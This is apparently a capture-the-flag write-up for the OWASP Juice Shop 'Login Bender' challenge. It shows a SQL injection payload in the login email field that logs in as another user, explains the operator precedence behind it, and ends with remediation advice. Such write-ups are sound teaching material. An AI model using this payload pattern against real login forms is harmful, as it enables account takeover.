# Login Bender

- **Difficulty:** ⭐⭐⭐
- **Category:** Injection
- **Date solved:** 2026-12-02

## The goal

Log in with **Bender's** user account, without knowing his password.

## Background

Same vulnerability as [Login Jim](02-login-jim.md): the login endpoint builds
its SQL query by pasting the email straight into the string, so SQL injection in
the email field lets me control which user the query returns.

## What I did

### Step 1: Inject Bender's email

I captured the login request in Burp and used Bender's email with the same SQL
fragment, plus any password:

```json
{
  "email": "bender@juice-sh.op' OR '1'='1",
  "password": "11111111"
}
```

![Burp request with the SQLi email, and the response returning Bender's token](../screenshots/03-login-bender/sqli-login.png)

### Step 2: Why it returns Bender

Injected into the query, this becomes:

```sql
WHERE email = 'bender@juice-sh.op' OR '1'='1' AND password = '...' AND deletedAt IS NULL
```

Because **`AND` binds tighter than `OR`**, it reads as:

```sql
WHERE email = 'bender@juice-sh.op'
   OR ('1'='1' AND password = '...' AND deletedAt IS NULL)
```

The bracketed half is false (wrong password), so only
`email = 'bender@juice-sh.op'` is left, and the query returns Bender's row. The
app logs in as that row.

### Step 3: Confirm it worked

The response was `200 OK` with a token for Bender's account:

```
"umail": "bender@juice-sh.op",
"bid": 3
```

The challenge was solved.

## Why it works

The query is built by concatenating the email into the SQL string, so a single
quote breaks out of the string and lets me inject logic. Swapping the email is
all it takes to log in as any user I can name.

## What I learned

- Once one SQL-injection login works, the same payload targets **any** user just
  by changing the email: Jim, Bender, or anyone else.
- The fix is the same for all of them, because they share one root cause.

## Remediation

**Vulnerability:** SQL injection in the login query. OWASP Top 10
**A03:2021 – Injection**.

How a developer should fix it:

1. **Use parameterised queries / prepared statements**, so the email is always
   treated as data, never as SQL.
2. **Use an ORM safely**, letting it bind parameters instead of building query
   strings by hand.
3. **Hash and salt passwords**, so a returned row still can't be abused directly.
